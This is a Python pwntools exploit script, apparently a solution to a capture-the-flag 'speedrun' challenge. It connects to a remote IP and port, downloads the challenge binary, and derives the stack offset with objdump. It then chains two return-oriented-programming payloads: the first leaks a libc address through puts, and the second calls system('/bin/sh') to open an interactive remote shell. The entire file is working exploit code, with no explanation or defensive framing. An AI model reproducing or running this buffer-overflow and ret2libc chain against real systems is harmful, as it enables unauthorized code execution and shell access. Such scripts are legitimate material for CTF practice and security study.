from pwn import *
import base64
import os
import binascii

#conn = process(["/usr/bin/env", "python3", "speedrun.py"])
conn = remote("143.244.152.111", 42016)

conn.recvuntil("---------------------------BEGIN  DATA---------------------------\n")
binary = base64.b64decode(conn.recvuntil("-")[:-1])
conn.recvline()
open("elf", "wb").write(binary)

elf = ELF("elf")
libc = ELF("libc.so.6")
rop = ROP(elf)
#conn = elf.process()
offset = int(os.popen("objdump -d elf | grep '<main>' -A 14 | grep sub | grep -o '0x[0-9a-f]*'").read(), 0) + 8
log.info("Offset: " + str(offset))

pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
ret = rop.find_gadget(['ret'])[0]

puts_plt = elf.plt['puts']
main_plt = elf.symbols['main']
puts_got = elf.got['puts']

payload = b'A'*(offset-8)
payload += p64(ret)
payload += p64(pop_rdi)
payload += p64(puts_got)
payload += p64(puts_plt)
payload += p64(main_plt)
conn.sendline(payload)

conn.recvline()

puts_libc = int(binascii.hexlify(conn.recvline()[::-1]).replace(b'0a', b'').decode(), 16)

log.info("puts() libc: " + hex(puts_libc))

libc.address = puts_libc - libc.symbols['puts']
bin_sh = next(libc.search(b"/bin/sh"))
system_libc = libc.symbols['system']

log.info("libc base: " + hex(libc.address))
log.info("system(): " + hex(system_libc))
log.info("/bin/sh: " + hex(bin_sh))

payload = b'A'*offset
payload += p64(ret)
payload += p64(pop_rdi)
payload += p64(bin_sh)
payload += p64(system_libc)

conn.sendline(payload)
conn.recvline()

try:
	os.remove("elf")
	os.remove("core")
except:
	pass

conn.interactive()

